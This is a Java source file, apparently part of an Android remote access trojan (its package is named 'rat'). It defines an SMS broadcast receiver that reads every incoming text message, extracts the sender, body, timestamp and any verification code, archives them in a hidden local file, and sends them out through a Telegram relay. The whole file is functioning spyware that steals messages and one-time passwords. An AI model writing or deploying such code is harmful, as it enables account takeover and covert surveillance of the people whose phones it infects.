package com.reconstruction.rat.services;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.provider.Telephony;
import android.telephony.SmsMessage;

import com.reconstruction.rat.collectors.SmsCollector;
import com.reconstruction.rat.config.Config;
import com.reconstruction.rat.nativebridge.NativeBridge;
import com.reconstruction.rat.network.TelegramRelay;
import com.reconstruction.rat.util.Logx;

import org.json.JSONObject;

import java.io.File;
import java.io.FileWriter;

public class SmsReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        try {
            SmsMessage[] messages = Telephony.Sms.Intents.getMessagesFromIntent(intent);
            if (messages == null || messages.length == 0) {
                return;
            }
            StringBuilder body = new StringBuilder();
            String address = "";
            long timestamp = 0;
            for (SmsMessage message : messages) {
                if (message == null) {
                    continue;
                }
                body.append(message.getMessageBody());
                address = message.getOriginatingAddress();
                timestamp = message.getTimestampMillis();
            }

            String text = body.toString();
            JSONObject payload = new JSONObject();
            payload.put("address", address == null ? "" : address);
            payload.put("body", text);
            payload.put("ts", timestamp);

            String code = SmsCollector.extractCode(text);
            if (code != null) {
                payload.put("code", code);
            }

            NativeBridge.onSmsReceived(address == null ? "" : address, text, 0);
            archive(context, payload.toString());
            TelegramRelay.configure(context);
            TelegramRelay.post("SMS\n" + payload.toString(2));
            Logx.d("sms from " + address);
        } catch (Exception e) {
            Logx.e("sms receiver: " + e.getMessage());
        }
    }

    private void archive(Context context, String line) {
        try {
            File dir = new File(context.getFilesDir(), Config.DIR_SMS_ARCHIVE);
            if (!dir.exists()) {
                dir.mkdirs();
            }
            File file = new File(dir, "sms_archive.txt");
            try (FileWriter writer = new FileWriter(file, true)) {
                writer.write(line);
                writer.write('\n');
            }
        } catch (Exception ignored) {
        }
    }
}
